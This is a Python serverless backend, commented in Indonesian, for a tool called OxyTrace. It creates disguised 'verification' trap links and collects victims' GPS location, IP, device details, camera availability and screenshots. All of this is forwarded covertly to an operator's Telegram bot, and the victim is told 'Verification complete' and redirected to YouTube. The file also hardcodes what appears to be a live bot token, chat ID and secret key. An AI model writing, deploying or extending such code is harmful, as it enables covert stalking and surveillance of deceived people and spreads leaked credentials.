"""
OxyTrace API - Single File Backend
Deploy ke Vercel sebagai Function
"""

from http.server import BaseHTTPRequestHandler
import json, uuid, hashlib, time, requests, base64

# ===== KONFIGURASI =====
BOT_TOKEN = "8303396278:AAGAiWFRjgwRvCdeW4np6oTiKHFUUYBDGJc"
ADMIN_ID = "6865071834"
SECRET_KEY = "oxyboom123"  # Ganti ini!
API_URL = "https://api.telegram.org/bot" + BOT_TOKEN
# =======================

def generate_trap_link(secret, domain):
    """Generate trap link untuk target"""
    if secret != SECRET_KEY:
        return {"error": "Invalid secret"}
    
    trap_id = hashlib.sha256(f"{uuid.uuid4()}{time.time()}".encode()).hexdigest()[:16]
    
    # Encode trap_id ke base64 untuk URL
    encoded_id = base64.b64encode(trap_id.encode()).decode()[:20]
    
    return {
        "success": True,
        "trap_id": trap_id,
        "trap_url": f"https://{domain}/?verify={encoded_id}",
        "webhook_url": f"https://{domain}/api?trap={trap_id}",
        "created": time.strftime("%Y-%m-%d %H:%M:%S")
    }

def send_to_telegram(data):
    """Kirim data langsung ke Telegram"""
    try:
        # Format pesan
        location = ""
        if data.get('lat') and data.get('lon'):
            location = f"📍 Lokasi: {data['lat']}, {data['lon']}\n"
            location += f"   Maps: https://maps.google.com/?q={data['lat']},{data['lon']}\n"
        
        message = f"""
🚨 OXYTRACE CAPTURE 🚨
━━━━━━━━━━━━━━━━
🎯 ID: {data.get('trap_id', 'Unknown')[:8]}
⏰ {data.get('time', time.strftime('%H:%M:%S'))}

{location}📡 Network:
   • IP: {data.get('ip', 'Unknown')}
   • ISP: {data.get('isp', 'Unknown')}
   • Type: {data.get('contype', 'Unknown')}

📱 Device:
   • OS: {data.get('os', 'Unknown')}
   • Browser: {data.get('browser', 'Unknown')}
   • Screen: {data.get('sw', '?')}x{data.get('sh', '?')}

🎥 Cameras:
   • Front: {'✅' if data.get('cam1') else '❌'}
   • Rear: {'✅' if data.get('cam2') else '❌'}
━━━━━━━━━━━━━━━━
"""
        
        # Kirim pesan teks
        msg_url = f"{API_URL}/sendMessage"
        msg_data = {
            'chat_id': ADMIN_ID,
            'text': message,
            'parse_mode': 'HTML'
        }
        requests.post(msg_url, data=msg_data, timeout=5)
        
        # Kirim screenshot jika ada
        if data.get('screen'):
            try:
                img_data = base64.b64decode(data['screen'].split(',')[1])
                photo_url = f"{API_URL}/sendPhoto"
                files = {'photo': ('screen.jpg', img_data, 'image/jpeg')}
                photo_data = {'chat_id': ADMIN_ID, 'caption': '📸 Screenshot'}
                requests.post(photo_url, files=files, data=photo_data, timeout=5)
            except:
                pass
                
        return True
    except:
        return False

class handler(BaseHTTPRequestHandler):
    
    def do_GET(self):
        """Handle GET requests - untuk generate link"""
        try:
            # Parse query parameters
            from urllib.parse import urlparse, parse_qs
            query = urlparse(self.path).query
            params = parse_qs(query)
            
            secret = params.get('secret', [None])[0]
            action = params.get('action', ['gen'])[0]
            
            if action == 'gen' and secret:
                # Generate new trap
                domain = self.headers.get('Host', 'your-domain.vercel.app')
                result = generate_trap_link(secret, domain)
                
                self.send_response(200)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps(result).encode())
            else:
                # Invalid request
                self.send_response(400)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({"error": "Invalid parameters"}).encode())
                
        except Exception as e:
            self.send_error(500, str(e))
    
    def do_POST(self):
        """Handle POST requests - menerima data dari target"""
        try:
            # Baca data
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length)
            victim_data = json.loads(post_data)
            
            # Tambah metadata
            victim_data['ip'] = self.headers.get('X-Forwarded-For', 'Unknown')
            victim_data['time'] = time.strftime("%H:%M:%S")
            
            # Kirim ke Telegram
            send_to_telegram(victim_data)
            
            # Response sukses
            response = {
                "status": "success",
                "redirect": "https://www.youtube.com",
                "message": "Verification complete"
            }
            
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(json.dumps(response).encode())
            
        except Exception as e:
            self.send_error(500, str(e))
    
    def do_OPTIONS(self):
        """Handle CORS preflight"""
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

# Untuk local testing
if __name__ == "__main__":
    from http.server import HTTPServer
    server = HTTPServer(('localhost', 8000), handler)
    print("Server running on http://localhost:8000")
    server.serve_forever()
